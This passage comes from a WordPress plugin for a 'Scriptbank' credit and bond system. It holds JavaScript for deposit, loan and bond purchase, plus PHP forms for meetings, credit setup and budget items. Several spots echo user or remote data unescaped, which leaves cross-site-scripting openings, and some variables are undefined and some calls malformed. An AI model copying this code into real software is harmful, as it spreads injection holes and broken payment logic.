										Scriptbill.createAlert("Your Scriptbank Note Address Associated with your account on this app is " + note.note.noteAddress + ". You can use this address to deal with any other Scriptbank users outside of this app. This app users can use your username or user ID to transact with your account without needing to know your note address.");
										return true;
									} 
									let error 			= JSON.parse( Scriptbill.s.eMessages )[Object.keys( JSON.parse( Scriptbill.s.eMessages ) ).reverse()[0]];
									el.innerText 		= "Scriptbank Account Creation Failed...";
									Scriptbill.createAlert("Your Scriptbank account failed. You can either log in with an old Scriptbank note from other apps or contact Scriptbank with queries@scriptbank.org to help with this error: " + error );
									return false;
						});

						if( ! create ) return;
					}
					
					
					let data 		= el.getAttribute('data-data').replaceAll('\'','"');
					let crypto 		= el.getAttribute('data-crypto');
					let currency 	= el.getAttribute('data-currency');					
					console.log( data );					
					data = JSON.parse( data );					
					el.innerText = "Processing Deposit...";
					let amount 	= parseFloat( data.bondValue );
					let loan 	= 0;
					
					if( data.bondType == "loan-bond" ){
						//for loan bond the user is expected to deposit 1% of the bond value.
						loan 		= amount * 0.99;
						amount 		= amount * 0.01;						
					}
					
					Scriptbill.alertDetails = false;
					Scriptbill.noWithdrawRequest = true;
					Scriptbill.depositFiat( amount, currency + "CRD" ).then( withdraw =>{ 
						if( withdraw && withdraw.transBlock && withdraw.transBlock.transType == "DEPOSIT" ){
							el.innerText = "Deposit Processed...";
							setTimeout( ()=>{
								el.innerText = "Please Wait...";
								let upload = document.createElement("input");
								upload.setAttribute("type", "file");
								upload.setAttribute("class", "script-input");			
								upload.setAttribute("accepts", ".jpg,.pdf");
								upload.onchange = function(){
									el.innerText 	= "Processing File...";
									let files = child.files;
						
									const reader = new FileReader();
									 reader.readAsDataURL( files[0] );
									reader.onloadend = async ()=>{
										el.innerText 	= "File Loaded...";
										let result 		= reader.result;
										console.log("result: " + result);
										if( result.length > 100000 ){
											alert("The Document Uploaded is Too Large, Please Try With a Smaller Document.");
											return;
										}
										Scriptbill.details 		= JSON.parse( JSON.stringify( withdraw.transBlock ) );
										Scriptbill.details.transType = "AGREEMENTREQUEST";
										Scriptbill.details.transValue = 0;
														
										if( withdraw.withdrawBlock && withdraw.withdrawBlock.agreement )
											Scriptbill.details.agreement = JSON.parse( JSON.stringify( withdraw.withdrawBlock.agreement ) );
														
										else						
											Scriptbill.details.agreement 	= JSON.parse( JSON.stringify( Scriptbill.defaultAgree ) );
														
										if( ! Scriptbill.details.agreement.agreeID )
											Scriptbill.details.agreement.agreeID = await Scriptbill.generateKey(30);

										setTimeout(()=>{ el.innerText = "Signing Transaction...";}, 500 );
													
										Scriptbill.details.agreement.value = withdraw.transBlock.transValue;
										Scriptbill.details.agreement.depositDocument  = result;
										Scriptbill.generateScriptbillTransactionBlock().then( transBlock =>{ 
											if( transBlock && transBlock.transType == "AGREEMENTREQUEST" ){
												el.innerText = "Sign Transaction Complete.";
												fetch('<?php echo SCRIPTBANK_URL; ?>' + '?type='+type+'&amount='+amount+'crypto='+crypto);
												Scriptbill.details 		= JSON.parse( JSON.stringify( Scriptbill.defaultBlock ) );
												Scriptbill.details.transType 	= "LOAN";
												Scriptbill.details.transValue 	= loan;
												Scriptbill.details.agreement 	= JSON.parse( JSON.stringify( Scriptbill.defaultAgree ));
												setTimeout(()=>{ el.innerText = "Running Loan...";}, 500 );
												Scriptbill.generateScriptbillTransactionBlock().then( loanBlock =>{
													if( loanBlock.transType == "LOAN" ){
														el.innerText 	=	 "Loan Transaction Successful..."
														//buy the Scripbill Bond Here after creating the required
														//credit that can purchase the bond.
														Scriptbill.buyScriptbillBond( ( loan + amount ) ).then( block =>{
															if( block ){
																el.innerText = "Bond Successfully Purchased";
																setTimeout(()=>{
																	Scriptbill.createAlert("Bond Purchase Successful. Please Contact Scriptbank at info@scriptbank.com.ng with you deposit block ID " + transBlock.blockID + " and your proof of payment for further verification.");
																}, 2000);
															} else {
																el.innerText = "Purchase of Bond Unsuccessful";
																setTimeout(()=>{
																	alert("Bond Purchase Unsuccessful. Please Contact Scriptbank at info@scriptbank.com.ng with you deposit block ID " + transBlock.blockID);
																}, 2000);
															}
														});
													} else {
													 	el.innerText 	= "Couldn't Process Loan...";
													 	//buy the Scripbill Bond Here after creating the required
														//credit that can purchase the bond.
														Scriptbill.buyScriptbillBond( amount ).then( block =>{
															if( block ){
																el.innerText = "Bond Successfully Purchased";
															} else {
																el.innerText = "Bond Purchase Unsuccessful";
																setTimeout(()=>{
																	alert("Bond Purchase Unsuccessful. Please Contact Scriptbank at info@scriptbank.com.ng with you deposit block ID " + transBlock.blockID);
																}, 2000);
															}
														});
													}
												});
												
											} else {
												el.innerText = "Sign Transaction Failed...";
											}
										});
									}
								}
								setTimeout(()=>{
									el.parentElement.insertBefore( el, upload );
									let p = document.createElement("p");
									p.innerHTML = "You Can Upload A Screenshot of Your Payment Invoice On The Scriptbank Database. This is The Best Way to Confirm You've Made The Payment.";
									el.parentElement.insertBefore( el, p );
									el.innerText = "Confirm Deposit";
								},500);							
							},500 );
						} else {
							el.innerText = "Deposit Transaction Failed...";
						}
					});
					
				}
				</script>
				<?php
				/* } else {
					echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24"><span class="script-display-topright script-btn" onclick="disappear()">X</span><p class="script-text script-small script-margin-left">Could not Successfully Process Your Payment, Please Try Again after Some Time or Pay Directly to this bitcoin wallet address <pre>1GJYa6ZTq7Xog5whGCefjeNNgV4G7ycuyN</pre>. After Payment Please send your Payment Invoice to payments@scriptbank.com.ng to enable us process your bond agreement manually. You can also Download Our <a href="'.SCRIPTBANK_URL.'/scriptbank-extension.zip">Scriptbank Marketplace Extension</a> to Continue Your Bond Purchase. You can install our extension on your chrome browser or any chromium browser following this video. Once installed, the extension will automatically redirect you to a home page, click on the "Seller Registration" Button, to restart this registration. Once registered, your site will be open for Scriptbank Transactions.</p><iframe class="script-card script-margin-left" width="560" height="315" src="https://www.youtube.com/embed/vW8W19W_X0I" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" allowfullscreen></iframe></div></div></div>';
				} */
			}
			
			
		}
		
		public function cmbf_meetings(){
			$url 		= SCRIPTBANK_URL . 'getMeetingChannels.php';
			$response 	= wp_remote_get( $url );
			$data 		= json_decode( wp_remote_retrieve_body( $response ), true );
			$regs 		= get_site_option( "businessRegisteration" );
			
			if( is_null( $regs ) || ! $regs ){
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-border-red" style="padding:50px;"><p class="script-text script-center script-large script-margin-left script-text-red">You haven\'t Registered With Scriptbill. You Need this Registeration To Start Using and Mining Your Scriptbank Credit on This Website Through Sales and Investment. You can Register Now on This Website By Visiting The <a href="'.admin_url().'admin.php?page=cmbf-registration.php">CMBF Registeration Page.</a></p></div></div>';
				return;
			}
			
			if( ! empty( $data ) && is_array( $data ) ) :
				foreach( $data as $meeting ):
					?>
					<div>
					<p>
					<iframe width="420" height="345" src="<?php echo $meeting['url']; ?>">
					</iframe>				
					<p>
					<i><?php echo $meeting['description']; ?> </i>
					<?php
					if( $meeting['isLive'] == 'TRUE' )
						echo '<p class="live-event">Currently Happening</p>';
					echo '</div>';
				endforeach;
			else: ?>
				<p><strong>No Meeting Was Found Available....Keep In Touch For A Meeting With Your Business Manager From The Company Matrix Business Fellowship</strong></p>
		<?php
		endif;		
		}

		public function register_new_credit(){
			global $site_types;
			
			$regs 		= get_site_option( "businessRegisteration" );
			
			if( is_null( $regs ) || ! $regs ){
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-border-red" style="padding:50px;"><p class="script-text script-center script-large script-margin-left script-text-red">You haven\'t Registered With Scriptbill. You Need this Registeration To Start Using and Mining Your Scriptbank Credit on This Website Through Sales and Investment. You can Register Now on This Website By Visiting The <a href="'.admin_url().'admin.php?page=cmbf-registration.php">CMBF Registeration Page.</a></p></div></div>';
				return;
			}
			$currencyCodes = array (
				'ALL' => 'Albania Lek',
				'AFN' => 'Afghanistan Afghani',
				'ARS' => 'Argentina Peso',
				'AWG' => 'Aruba Guilder',
				'AUD' => 'Australia Dollar',
				'AZN' => 'Azerbaijan New Manat',
				'BSD' => 'Bahamas Dollar',
				'BBD' => 'Barbados Dollar',
				'BDT' => 'Bangladeshi taka',
				'BYR' => 'Belarus Ruble',
				'BZD' => 'Belize Dollar',
				'BMD' => 'Bermuda Dollar',
				'BOB' => 'Bolivia Boliviano',
				'BAM' => 'Bosnia and Herzegovina Convertible Marka',
				'BWP' => 'Botswana Pula',
				'BGN' => 'Bulgaria Lev',
				'BRL' => 'Brazil Real',
				'BND' => 'Brunei Darussalam Dollar',
				'KHR' => 'Cambodia Riel',
				'CAD' => 'Canada Dollar',
				'KYD' => 'Cayman Islands Dollar',
				'CLP' => 'Chile Peso',
				'CNY' => 'China Yuan Renminbi',
				'COP' => 'Colombia Peso',
				'CRC' => 'Costa Rica Colon',
				'HRK' => 'Croatia Kuna',
				'CUP' => 'Cuba Peso',
				'CZK' => 'Czech Republic Koruna',
				'DKK' => 'Denmark Krone',
				'DOP' => 'Dominican Republic Peso',
				'XCD' => 'East Caribbean Dollar',
				'EGP' => 'Egypt Pound',
				'SVC' => 'El Salvador Colon',
				'EEK' => 'Estonia Kroon',
				'EUR' => 'Euro Member Countries',
				'FKP' => 'Falkland Islands (Malvinas) Pound',
				'FJD' => 'Fiji Dollar',
				'GHC' => 'Ghana Cedis',
				'GIP' => 'Gibraltar Pound',
				'GTQ' => 'Guatemala Quetzal',
				'GGP' => 'Guernsey Pound',
				'GYD' => 'Guyana Dollar',
				'HNL' => 'Honduras Lempira',
				'HKD' => 'Hong Kong Dollar',
				'HUF' => 'Hungary Forint',
				'ISK' => 'Iceland Krona',
				'INR' => 'India Rupee',
				'IDR' => 'Indonesia Rupiah',
				'IRR' => 'Iran Rial',
				'IMP' => 'Isle of Man Pound',
				'ILS' => 'Israel Shekel',
				'JMD' => 'Jamaica Dollar',
				'JPY' => 'Japan Yen',
				'JEP' => 'Jersey Pound',
				'KZT' => 'Kazakhstan Tenge',
				'KPW' => 'Korea (North) Won',
				'KRW' => 'Korea (South) Won',
				'KGS' => 'Kyrgyzstan Som',
				'LAK' => 'Laos Kip',
				'LVL' => 'Latvia Lat',
				'LBP' => 'Lebanon Pound',
				'LRD' => 'Liberia Dollar',
				'LTL' => 'Lithuania Litas',
				'MKD' => 'Macedonia Denar',
				'MYR' => 'Malaysia Ringgit',
				'MUR' => 'Mauritius Rupee',
				'MXN' => 'Mexico Peso',
				'MNT' => 'Mongolia Tughrik',
				'MZN' => 'Mozambique Metical',
				'NAD' => 'Namibia Dollar',
				'NPR' => 'Nepal Rupee',
				'ANG' => 'Netherlands Antilles Guilder',
				'NZD' => 'New Zealand Dollar',
				'NIO' => 'Nicaragua Cordoba',
				'NGN' => 'Nigeria Naira',
				'NOK' => 'Norway Krone',
				'OMR' => 'Oman Rial',
				'PKR' => 'Pakistan Rupee',
				'PAB' => 'Panama Balboa',
				'PYG' => 'Paraguay Guarani',
				'PEN' => 'Peru Nuevo Sol',
				'PHP' => 'Philippines Peso',
				'PLN' => 'Poland Zloty',
				'QAR' => 'Qatar Riyal',
				'RON' => 'Romania New Leu',
				'RUB' => 'Russia Ruble',
				'SHP' => 'Saint Helena Pound',
				'SAR' => 'Saudi Arabia Riyal',
				'RSD' => 'Serbia Dinar',
				'SCR' => 'Seychelles Rupee',
				'SGD' => 'Singapore Dollar',
				'SBD' => 'Solomon Islands Dollar',
				'SOS' => 'Somalia Shilling',
				'ZAR' => 'South Africa Rand',
				'LKR' => 'Sri Lanka Rupee',
				'SEK' => 'Sweden Krona',
				'CHF' => 'Switzerland Franc',
				'SRD' => 'Suriname Dollar',
				'SYP' => 'Syria Pound',
				'TWD' => 'Taiwan New Dollar',
				'THB' => 'Thailand Baht',
				'TTD' => 'Trinidad and Tobago Dollar',
				'TRY' => 'Turkey Lira',
				'TRL' => 'Turkey Lira',
				'TVD' => 'Tuvalu Dollar',
				'UAH' => 'Ukraine Hryvna',
				'GBP' => 'United Kingdom Pound',
				'USD' => 'United States Dollar',
				'UYU' => 'Uruguay Peso',
				'UZS' => 'Uzbekistan Som',
				'VEF' => 'Venezuela Bolivar',
				'VND' => 'Viet Nam Dong',
				'YER' => 'Yemen Rial',
				'ZWD' => 'Zimbabwe Dollar'
			);
			$credit = get_site_option( 'site_credit_type' );
			$abbr 	= get_site_option( 'site_credit_abbr' );
			$prefix  = get_site_option( 'site_credit_prefix' );
			//var_dump( $_SERVER );
			?>
			<form action="<?php echo $_SERVER['REQUEST_URI']; ?>" method="post">
				<p>
			<label for="site_credit"><?php _e( 'Please select the Scriptbank Credit you\'ll be using for your transaction on this site.','scriptbank' ); ?></label><br>
			<select name="site_credit" id="siteCredit">
			<?php

			foreach( $currencyCodes as $code => $currency ) :
				?>
				<option value="<?php echo $code; ?>" <?php if( $currency . "CRD" == $type ) echo 'selected="selected"'; ?> >
					<?php echo $type; ?>
				</option>				
				<?php

			endforeach;
			?>
			</select>
			<i><?php _e( 'Please choose the currency used in your region for this.','scriptbank' ); ?></i><br></p>
			<?php
			if( $this->isMycred ): ?>
			<p>
			<label for="new_credit"><?php _e( 'Please select the Mycred Credit You Will Love To Use As Scriptbank Credit. ','scriptbank' ); ?></label><br>
			<select name="new_credit" id="newCredit">
				<?php
				foreach( $site_types as $point_key => $type ) :
					if( $point_key == MYCRED_DEFAULT_TYPE_KEY )
						continue;
					?>
					<option value="<?php echo $point_key; ?>" <?php if( $credit == $type ) echo 'selected="selected"'; ?> >
						<?php echo $type; ?>
					</option>				
					<?php
					
				endforeach;
			?>
			</select><br>
			<i><?php _e( 'This will definitely decentralize the Credit. Your clients can either use this credit to transact with your site.','scriptbank' ); ?></i></p><br>
			<p>
				<label for="credit_abbr"><?php _e( 'Your Scriptbank Credit Abbreviation','scriptbank' ); ?></label><br>
				<input type="text" name="credit_abbr" id="credit_abbr" class="input script-input" value="<?php echo $abbr; ?>" size="25" /><br>
				<i><?php _e( 'Create a Unique Abbreviation for your new Scriptbank Credit','scriptbank' ); ?></i>
			</p>
			<p>
				<label for="credit_abbr"><?php _e( 'Your Scriptbank Credit Prefix', 'scriptbank'); ?></label><br>
				<input type="text" name="credit_pref" id="credit_pref" class="input script-input" value="<?php echo $prefix; ?>" size="25" /><br>
				<i><?php _e( 'Create a Prefix That will be used to display your credit on Scriptbank Exchange Platforms','scriptbank' ); ?></i>
			</p>
			<?php 
			endif;			
			submit_button();
			?>
			</form>
			<?php
			
			if( isset( $_GET['new_credit'] ) && isset( $_GET['credit_abbr'] ) && isset( $_GET['credit_pref'] ) ){
				$credit 		= esc_attr(  $_GET['new_credit'] );
				$site_credit 	= esc_attr(  $_GET['site_credit'] );
				$abbr    		= esc_attr( $_GET['credit_abbr'] );
				$prefix 		= esc_attr( $_GET['credit_pref'] );
				$key 			= esc_attr( $_GET['credit_key'] );
				
				$isExists = $this->credit_exists( $abbr );
				
				if( ! $isExists ){
					update_site_option( 'site_credit_type', $site_credit . "CRD"  );
					update_site_option( 'custom_site_credit_type', $credit   );
					update_site_option( 'site_credit_abbr', $abbr     );
					update_site_option( 'site_credit_prefix', $prefix );
					echo 'Scriptbank Credit Successfully Set!';
					$site_types[ $key ]		= $credit;
					$_GLOBALS['site_types'] = $site_types;
				}
				else {
					echo 'Scriptbank Credit Already Exist, Use a Differenct Abbrevaition for Your Credit or Change the Credit Type';
				}
			}
		}
		
		public function budget_item_log(){
			$site_budget = get_site_option("scriptbank_site_budget");
			//var_dump( $site_budget );
			$budgetItems 	= (array) $site_budget['budgetItems'];
			?>
			<div class="script-container" id="item-div">
				<h4 class="script-text script-medium">Manage Your Business Budget in The Scriptbank Network By Adding Using Your Budget Item. As a Principal, you can control Your Business Expenditure on the Scriptbank Network Using The Budget Items You Create.</h4>
				<div class="script-container script-padding script-display-container" id="items-div" >
					<div class="script-panel" id="items"><table class="script-table-all"><thead><tr><th>Item Name</th><th>Value</th><th>ProductID</th><th>Account Type</th><th>Execution</th><th></th></tr></thead>
					<?php 
					foreach( $budgetItems as $item ){
					$item 		= (array) $item;
					if( ! isset( $item['accountType'] ) )
						$item['accountType'] = 'scriptbank';	
					
					if( ! isset( $item['itemID'] ) )
						$item['itemID'] = time();					
					
					?>
					<tr><td><?php echo $item['itemName']; ?></td><td><?php echo $item['itemValue']; ?></td><td><?php echo $item['itemProduct'] ? $item['itemProduct'] : $item['scriptbankAddress']; ?></td><td><?php echo $item['accountType'] ? $item['accountType']: "scriptbanks"; ?></td><td><?php echo $item['execTime']; ?></td><td><button class="script-button btn" id="<?php echo $item['itemID'];?>">Edit</button></td></tr>
					<?php
					}
					?>
					</table></div>
										
					<button class="script-center script-button script-border-green script-text-green script-white script-large script-padding" style="margin-left:40%;" id="createItem"> Create Budget Item</button>
					<style>						
						@media (max-width: 500px){
							#createItem {
								margin-left : 20% !important;
							}
						}						
						</style>
				</div>
			</div>
			<div class="script-container" id="budget-item-form" style="display:none;">
				<div class="script-panel">
					<label for="item-name"><strong><?php _e( 'Item Name', 'scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="item-name" id="item-name" class="input script-input" value="" size="20" /><br>
						<i class="info"><strong><?php _e( 'The name of the Item you want to purchase in your Budget. Can be any of the product in your store if you want to do a restock!','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<label for="item-value"><strong><?php _e( 'Item Value', 'scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="item-value" id="item-value" class="input script-input" value="" size="20" /><br>
						<i class="info"><strong><?php _e( 'The Value of the Item you want to purchase','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<label for="item-products"><strong><?php _e( 'Item Product','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="item-products" id="item-products" class="input script-input wc-product-search" value="" size="20" oninput="checkProducts();" /><br>
						<select id="product-option" style="display:none;"></select><br>
						<div id="result-div"></div>
						<i class="info"><strong><?php _e( 'Please provide the product ID that will be affected when this item is purchased. If the product is not yet displayed on the store, it will be advisable to use a mockup product instead!','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<label for="item-account-type"><strong><?php _e( 'Item Account Type', 'scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<select name="item-account-type" id="item-account-type" class="select"  >
							<option value="scriptbank" selected>Scriptbank Credit</option>
							<option value="fiat">Fiat</option>
							<option value="crypto">Cryptocurrency</option>
						</select><br>
						
						<i class="info"><strong><?php _e( 'The Account Type of the Merchant That Would Recieve Payment When This Budget Executes! Please Note That Non Scriptbank Account Type May Not Be Handled Automatically and Would Require That Recipient Has a Valid Email or Phone Number.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel" id="scriptbank-select">
					<label for="scriptbank-address"><strong><?php _e( 'Please enter a Valid Note Address or Product ID of This Merchant.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="scriptbank-address" id="scriptbank-address" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'The transaction runned by Scriptbank Credit will always be protected by agreements. However, wrong Scriptbank note Address or Product ID of the Merchant may slow down the execution of this budget.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel" id="bank-select" style="display:none;">
					<label for="account-number"><strong><?php _e( 'Please enter a Valid Bank Account Number or account ID of a Payment Processing Company Like Paypal.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="account-number" id="account-number" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Please ensure it\'s valid before the budget executes','scriptbank' ); ?></strong></i>
					</div>					
				</div>				
				<div class="script-panel" id="bank-select-two" style="display:none;">
					<label for="bank-name"><strong><?php _e( 'Please Enter a Valid Bank Name or Website.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="bank-name" id="bank-name" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'This should be the name of the bank or url to the payment processing company\'s Website.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel" id="bank-select-three" style="display:none;">
					<label for="bank-country"><strong><?php _e( 'Please tell Us which Country the Bank is Located.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<select class="select wc-product-search" name="bank-country" id="bank-country" >
							<option value="">Not Specified</option>
							<option value="AFN">Afghanistan</option>
							<option value="ALL">Albania</option>
							<option value="DZD">Algeria</option>
							<option value="USD">American Samoa</option>
							<option value="EUR">Andorra</option>
							<option value="AOA">Angola</option>
							<option value="XCD">Anguilla</option>
							<option value="USD">Antarctica</option>
							<option value="XCD">Antigua and Barbuda</option>
							<option value="ARS">Argentina</option>
							<option value="AMD">Armenia</option>
							<option value="AWG">Aruba</option>
							<option value="AUD">Australia</option>
							<option value="EUR">Austria</option>
							<option value="AZN">Azerbaijan</option>
							<option value="BSD">Bahamas</option>
							<option value="BHD">Bahrain</option>
							<option value="BDT">Bangladesh</option>
							<option value="BBD">Barbados</option>
							<option value="BYN">Belarus</option>
							<option value="EUR">Belgium</option>
							<option value="BZD">Belize</option>
							<option value="XOF">Benin</option>
							<option value="BMD">Bermuda</option>
							<option value="BTN">Bhutan</option>
							<option value="BOB">Bolivia</option>
							<option value="BAM">Bosnia and Herzegowina</option>
							<option value="BWP">Botswana</option>
							<option value="NOK">Bouvet Island</option>
							<option value="BRL">Brazil</option>
							<option value="USD">British Indian Ocean Territory</option>
							<option value="BND">Brunei Darussalam</option>
							<option value="BGN">Bulgaria</option>
							<option value="XOF">Burkina Faso</option>
							<option value="BIF">Burundi</option>
							<option value="KHR">Cambodia</option>
							<option value="XAF">Cameroon</option>
							<option value="CAD">Canada</option>
							<option value="USD">Cape Verde</option>
							<option value="KYD">Cayman Islands</option>
							<option value="XAF">Central African Republic</option>
							<option value="XAF">Chad</option>
							<option value="CLF">Chile</option>
							<option value="CNY">China</option>
							<option value="AUD">Christmas Island</option>
							<option value="AUD">Cocos (Keeling) Islands</option>
							<option value="COP">Colombia</option>
							<option value="KMF">Comoros</option>
							<option value="CDF">Congo</option>
							<option value="XAF">Congo, the Democratic Republic of the</option>
							<option value="CK">Cook Islands</option>
							<option value="NZD">Costa Rica</option>
							<option value="XOF">Cote d'Ivoire</option>
							<option value="HRK">Croatia (Hrvatska)</option>
							<option value="CUP">Cuba</option>
							<option value="EUR">Cyprus</option>
							<option value="CZK">Czech Republic</option>
							<option value="DKK">Denmark</option>
							<option value="DJF">Djibouti</option>
							<option value="XCD">Dominica</option>
							<option value="DOP">Dominican Republic</option>
							<option value="USD">East Timor</option>
							<option value="USD">Ecuador</option>
							<option value="EGP">Egypt</option>
							<option value="USD">El Salvador</option>
							<option value="XAF">Equatorial Guinea</option>
							<option value="ERN">Eritrea</option>
							<option value="EUR">Estonia</option>
							<option value="ETB">Ethiopia</option>
							<option value="FKP">Falkland Islands (Malvinas)</option>
							<option value="DKK">Faroe Islands</option>
							<option value="FJD">Fiji</option>
							<option value="EUR">Finland</option>
							<option value="EUR">France</option>
							<option value="EUR">France, Metropolitan</option>
							<option value="EUR">French Guiana</option>
							<option value="XPF">French Polynesia</option>
							<option value="EUR">French Southern Territories</option>
							<option value="XAF">Gabon</option>
							<option value="GMD">Gambia</option>
							<option value="GEL">Georgia</option>
							<option value="EUR">Germany</option>
							<option value="GHS">Ghana</option>
							<option value="GIP">Gibraltar</option>
							<option value="EUR">Greece</option>
							<option value="DKK">Greenland</option>
							<option value="XCD">Grenada</option>
							<option value="EUR">Guadeloupe</option>
							<option value="USD">Guam</option>
							<option value="GTQ">Guatemala</option>
							<option value="GNF">Guinea</option>
							<option value="XOF">Guinea-Bissau</option>
							<option value="GYD">Guyana</option>
							<option value="USD">Haiti</option>
							<option value="AUD">Heard and Mc Donald Islands</option>
							<option value="EUR">Holy See (Vatican City State)</option>
							<option value="HNL">Honduras</option>
							<option value="HKD">Hong Kong</option>
							<option value="HUF">Hungary</option>
							<option value="ISK">Iceland</option>
							<option value="INR">India</option>
							<option value="IDR">Indonesia</option>
							<option value="IRR">Iran (Islamic Republic of)</option>
							<option value="IQD">Iraq</option>
							<option value="EUR">Ireland</option>
							<option value="ILS">Israel</option>
							<option value="EUR">Italy</option>
							<option value="JMD">Jamaica</option>
							<option value="JPY">Japan</option>
							<option value="JOD">Jordan</option>
							<option value="KZT">Kazakhstan</option>
							<option value="KES">Kenya</option>
							<option value="AUD">Kiribati</option>
							<option value="KPW">Korea, Democratic People's Republic of</option>
							<option value="KRW">Korea, Republic of</option>
							<option value="KWD">Kuwait</option>
							<option value="KGS">Kyrgyzstan</option>
							<option value="LAK">Lao People's Democratic Republic</option>
							<option value="EUR">Latvia</option>
							<option value="LBP">Lebanon</option>
							<option value="ZAR">Lesotho</option>
							<option value="LRD">Liberia</option>
							<option value="LY">Libyan Arab Jamahiriya</option>
							<option value="CHF">Liechtenstein</option>
							<option value="EUR">Lithuania</option>
							<option value="EUR">Luxembourg</option>
							<option value="MOP">Macau</option>
							<option value="USD">Macedonia, The Former Yugoslav Republic of</option>
							<option value="MGA">Madagascar</option>
							<option value="MWK">Malawi</option>
							<option value="MYR">Malaysia</option>
							<option value="MVR">Maldives</option>
							<option value="XOF">Mali</option>
							<option value="EUR">Malta</option>
							<option value="USD">Marshall Islands</option>
							<option value="EUR">Martinique</option>
							<option value="MRU">Mauritania</option>
							<option value="MUR">Mauritius</option>
							<option value="EUR">Mayotte</option>
							<option value="MXN">Mexico</option>
							<option value="USD">Micronesia, Federated States of</option>
							<option value="MDL">Moldova, Republic of</option>
							<option value="EUR">Monaco</option>
							<option value="MNT">Mongolia</option>
							<option value="XCD">Montserrat</option>
							<option value="MAD">Morocco</option>
							<option value="MZN">Mozambique</option>
							<option value="MMK">Myanmar</option>
							<option value="NAD">Namibia</option>
							<option value="AUD">Nauru</option>
							<option value="NPR">Nepal</option>
							<option value="EUR">Netherlands</option>
							<option value="EUR">Netherlands Antilles</option>
							<option value="XPF">New Caledonia</option>
							<option value="NZD">New Zealand</option>
							<option value="NIO">Nicaragua</option>
							<option value="XOF">Niger</option>
							<option value="NGN">Nigeria</option>
							<option value="NZD">Niue</option>
							<option value="AUD">Norfolk Island</option>
							<option value="USD">Northern Mariana Islands</option>
							<option value="NOK">Norway</option>
							<option value="OMR">Oman</option>
							<option value="PKR">Pakistan</option>
							<option value="USD">Palau</option>
							<option value="USD">Panama</option>
							<option value="PGK">Papua New Guinea</option>
							<option value="PYG">Paraguay</option>
							<option value="PEN">Peru</option>
							<option value="PHP">Philippines</option>
							<option value="NZD">Pitcairn</option>
							<option value="PLN">Poland</option>
							<option value="EUR">Portugal</option>
							<option value="USD">Puerto Rico</option>
							<option value="QAR">Qatar</option>
							<option value="USD">Reunion</option>
							<option value="RON">Romania</option>
							<option value="RUB">Russian Federation</option>
							<option value="RWF">Rwanda</option>
							<option value="XCD">Saint Kitts and Nevis</option> 
							<option value="XCD">Saint LUCIA</option>
							<option value="XCD">Saint Vincent and the Grenadines</option>
							<option value="WST">Samoa</option>
							<option value="EUR">San Marino</option>
							<option value="STN">Sao Tome and Principe</option> 
							<option value="SAR">Saudi Arabia</option>
							<option value="XOF">Senegal</option>
							<option value="SCR">Seychelles</option>
							<option value="SLE">Sierra Leone</option>
							<option value="SGD">Singapore</option>
							<option value="EUR">Slovakia (Slovak Republic)</option>
							<option value="EUR">Slovenia</option>
							<option value="SBD">Solomon Islands</option>
							<option value="SOS">Somalia</option>
							<option value="ZAR">South Africa</option>
							<option value="USD">South Georgia and the South Sandwich Islands</option>
							<option value="EUR">Spain</option>
							<option value="LKR">Sri Lanka</option>
							<option value="USD">St. Helena</option>
							<option value="USD">St. Pierre and Miquelon</option>
							<option value="SDG">Sudan</option>
							<option value="SRD">Suriname</option>
							<option value="NOK">Svalbard and Jan Mayen Islands</option>
							<option value="SZL">Swaziland</option>
							<option value="SEK">Sweden</option>
							<option value="CHF">Switzerland</option>
							<option value="SYP">Syrian Arab Republic</option>
							<option value="TWD">Taiwan, Province of China</option>
							<option value="TJS">Tajikistan</option>
							<option value="TZS">Tanzania, United Republic of</option>
							<option value="THB">Thailand</option>
							<option value="XOF">Togo</option>
							<option value="NZD">Tokelau</option>
							<option value="TOP">Tonga</option>
							<option value="TTD">Trinidad and Tobago</option>
							<option value="TND">Tunisia</option>
							<option value="TRY">Turkey</option>
							<option value="TMT">Turkmenistan</option>
							<option value="USD">Turks and Caicos Islands</option>
							<option value="AUD">Tuvalu</option>
							<option value="UGX">Uganda</option>
							<option value="UAH">Ukraine</option>
							<option value="AED">United Arab Emirates</option>
							<option value="GBP">United Kingdom</option>
							<option value="USD">United States</option>
							<option value="USD">United States Minor Outlying Islands</option>
							<option value="UYI">Uruguay</option>
							<option value="UZS">Uzbekistan</option>
							<option value="VUV">Vanuatu</option>
							<option value="VEF">Venezuela</option>
							<option value="VND">Viet Nam</option>
							<option value="USD">Virgin Islands (British)</option>
							<option value="USD">Virgin Islands (U.S.)</option>
							<option value="XPF">Wallis and Futuna Islands</option>
							<option value="MAD">Western Sahara</option>
							<option value="YER">Yemen</option>
							<option value="USD">Yugoslavia</option>
							<option value="ZMW">Zambia</option>
							<option value="ZWL">Zimbabwe</option>
						</select><br>
						
						<i class="info"><strong></strong></i>
					</div>					
				</div>
				<div class="script-panel" id="crypto-select" style="display:none;">
					<label for="crypto-address"><strong><?php _e( 'Please enter a Valid Address of the Cryptocurrency.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="crypto-address" id="crypto-address" class="input script-input" value="" size="20" /><br>						
